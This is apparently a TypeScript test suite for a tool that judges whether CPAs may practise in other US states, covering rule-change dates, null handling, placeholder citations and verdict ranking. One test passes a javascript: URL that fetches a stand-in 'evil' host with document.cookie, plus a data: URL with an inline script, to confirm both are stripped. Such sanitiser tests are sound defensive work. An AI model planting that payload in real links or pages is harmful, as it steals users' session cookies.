describe("FLUX-3 (AuditLab, 2026-08-22): verified_date can't be post-dated in advance -- forward_updated_for_change_on is the real signal for that", () => {
  it("Missouri's REAL pattern: forward_updated_for_change_on set BEFORE the change date settles it, even though verified_date is still in the past", () => {
    // Simulate "now" as ON the change date -- forward_updated_for_change_on
    // is exactly the case where the research happened days EARLIER (its own
    // point) and verified_date can never be bumped to cover it.
    const changesOn = new Date(Date.now() - 1 * 86_400_000).toISOString().slice(0, 10);
    const researchedEarlier = new Date(Date.now() - 12 * 86_400_000).toISOString().slice(0, 10);
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: changesOn,
      verified_date: researchedEarlier, // the actual research date -- BEFORE the change, can never satisfy verified_date >= rule_changes_on
      forward_updated_for_change_on: changesOn, // the deliberate signal: fields were forward-updated for this exact change
    });
    const res = evaluateMobility(input(), rule);
    expect(res.overall).toBe("clear");
    expect(res.individual.requirements.join(" ")).toMatch(new RegExp(`changed on ${changesOn}`, "i"));
  });

  it("a forward_updated_for_change_on recorded for a DIFFERENT date than the current rule_changes_on does not settle it", () => {
    // Guards the exact risk the field's own docstring names: rule_changes_on
    // gets corrected/revised (still in the past, so the naive date check
    // alone would pass) and a stale forward-update flag recorded for the
    // OLD date must not silently carry over to cover the new one.
    const revisedChangesOn = new Date(Date.now() - 1 * 86_400_000).toISOString().slice(0, 10);
    const staleForwardUpdate = new Date(Date.now() - 10 * 86_400_000).toISOString().slice(0, 10);
    const researchedEvenEarlier = new Date(Date.now() - 20 * 86_400_000).toISOString().slice(0, 10);
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: revisedChangesOn,
      verified_date: researchedEvenEarlier, // also before revisedChangesOn -- doesn't satisfy the post-hoc path either
      forward_updated_for_change_on: staleForwardUpdate, // recorded for the OLD, since-revised date
    });
    expect(evaluateMobility(input(), rule).overall).toBe("not_verified");
  });

  it("forward_updated_for_change_on alone (no rule_changes_on at all) does not settle an undated flux row", () => {
    const rule = verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: null,
      forward_updated_for_change_on: "2026-08-28",
    });
    expect(evaluateMobility(input(), rule).overall).toBe("not_verified");
  });
});

describe("REGRESSION: the critical undefined-is-not-null defect (2026-07-30 review)", () => {
  it("an OMITTED field must NOT produce a permissive verdict -- reproduced over HTTP before the fix", () => {
    // The natural failure: a researcher adds a state with the citation they
    // found and omits the fields they could not verify (the obvious reading
    // of "when in doubt, leave it null"). Every guard was `=== null`, so
    // `undefined` sailed past both it and the `=== false` check into the
    // permissive branch -- yielding "practice privilege exists, no notice
    // or fee" from a row that verified none of it.
    const partial = normalizeRuleRow({
      state: "Texas",
      state_slug: "texas",
      citation: "Tex. Occ. Code s 901.462",
      citation_url: "https://example.gov/s",
      source_url: "https://example.gov/b",
      verified_date: new Date().toISOString().slice(0, 10),
      confidence: "single_source",
      // every determination field omitted
    });
    expect(partial).not.toBeNull();
    const res = evaluateMobility(input(), partial);
    expect(res.overall).toBe("not_verified");
    expect(res.individual.verdict).toBe("not_verified");
  });

  it("normalizes NON-BOOLEAN truthy/falsy values to null rather than trusting them", () => {
    // "false" (string) previously produced CLEAR with a "state extends
    // practice privilege" summary -- from a row that literally said no.
    for (const bogus of ["false", "true", 1, 0, "yes", {}, []]) {
      const row = normalizeRuleRow({
        state_slug: "texas",
        individual_practice_privilege: bogus,
        notice_required: bogus,
        fee_required: bogus,
        citation: "Tex. Occ. Code s 901.462",
        verified_date: new Date().toISOString().slice(0, 10),
        equivalence_test: "individual_criteria",
        rule_in_flux: false,
      });
      expect(row!.individual_practice_privilege, `value ${JSON.stringify(bogus)}`).toBeNull();
      expect(evaluateMobility(input(), row).overall).toBe("not_verified");
    }
  });

  it("preserves genuine booleans", () => {
    const row = normalizeRuleRow({
      state_slug: "texas",
      individual_practice_privilege: true,
      notice_required: false,
      citation: "Tex. Occ. Code s 901.462",
    });
    expect(row!.individual_practice_privilege).toBe(true);
    expect(row!.notice_required).toBe(false);
  });

  it("drops a row with no usable state_slug entirely", () => {
    for (const bad of [null, undefined, "string", [], {}, { state_slug: "" }, { state_slug: 5 }]) {
      expect(normalizeRuleRow(bad)).toBeNull();
    }
  });
});

describe("REGRESSION: placeholder citations and unsafe URLs", () => {
  it("a whitespace or placeholder citation cannot certify a CLEAR verdict", () => {
    // The guard was a truthiness test, so "   ", "TBD", "pending" all
    // satisfied it -- exactly the placeholder-as-source case it warned of.
    for (const c of ["   ", "TBD", "pending", "-", "n/a", "??", "unknown"]) {
      const rule = verifiedPermissiveRule({ citation: c });
      expect(evaluateMobility(input(), rule).overall, `citation ${JSON.stringify(c)}`).toBe("not_verified");
    }
  });

  it("still accepts a real citation", () => {
    expect(evaluateMobility(input(), verifiedPermissiveRule()).overall).toBe("clear");
  });

  it("strips javascript: and data: URLs -- HTML-escaping does NOT stop them in an href", () => {
    const row = normalizeRuleRow({
      state_slug: "texas",
      citation: "Tex. Occ. Code s 901.462",
      citation_url: "javascript:fetch('https://evil/'+document.cookie)",
      source_url: "data:text/html,<script>alert(1)</script>",
    });
    expect(row!.citation_url).toBeNull();
    expect(row!.source_url).toBeNull();
  });

  it("keeps http and https URLs", () => {
    const row = normalizeRuleRow({
      state_slug: "texas",
      citation_url: "https://ilga.gov/x",
      source_url: "http://board.example.gov/y",
    });
    expect(row!.citation_url).toBe("https://ilga.gov/x");
    expect(row!.source_url).toBe("http://board.example.gov/y");
  });
});

describe("REGRESSION: verdict semantics", () => {
  it("home state is NOT_APPLICABLE, not 'not verified' -- we are not claiming ignorance of their own state", () => {
    const res = evaluateMobility(input({ targetStateSlug: "california" }), verifiedPermissiveRule());
    expect(res.individual.verdict).toBe("not_applicable");
    expect(res.firm.verdict).toBe("not_applicable");
    expect(res.overall).toBe("not_applicable");
  });

  it("not_verified now OUTRANKS action_required in the overall verdict", () => {
    // action_required implies we evaluated the state ("do X and you're
    // set"), a stronger claim than we can make when any part is unverified.
    const res = evaluateMobility(input({ licenseInGoodStanding: false }), null);
    expect(res.individual.verdict).toBe("action_required");
    expect(res.firm.verdict).toBe("not_verified");
    expect(res.overall).toBe("not_verified");
  });

  it("a downgraded finding carries NO provenance", () => {
    const rule = verifiedPermissiveRule({ citation: "TBD", confidence: "single_source" });
    const res = evaluateIndividualMobility(input(), rule);
    expect(res.verdict).toBe("not_verified");
    expect(res.confidence).toBeNull();
    expect(res.citationUrl).toBeNull();
    expect(res.sourceUrl).toBeNull();
  });
});

describe("MOB-1/MOB-3: a past rule_changes_on does not claim 'rule changed' unless enacted", () => {
  const settled = (over: Partial<MobilityRuleRow> = {}) =>
    verifiedPermissiveRule({
      rule_in_flux: true,
      rule_changes_on: "2027-01-01",
      forward_updated_for_change_on: "2027-01-01",
      verified_date: "2027-01-02",
      ...over,
    });
  const now = new Date("2027-01-05T12:00:00Z");
  const text = (r: MobilityRuleRow) => JSON.stringify(evaluateMobility(input({ serviceType: "tax" }), r, now));
  it("enacted=false (Indiana shape): no 'rule changed on' text", () => {
    expect(text(settled({ mobility_rule_change_enacted: false }))).not.toMatch(/rule changed on/);
  });
  it("enacted unset keeps legacy behaviour (graded rows unchanged)", () => {
    expect(text(settled())).toMatch(/rule changed on 2027-01-01/);
  });
});
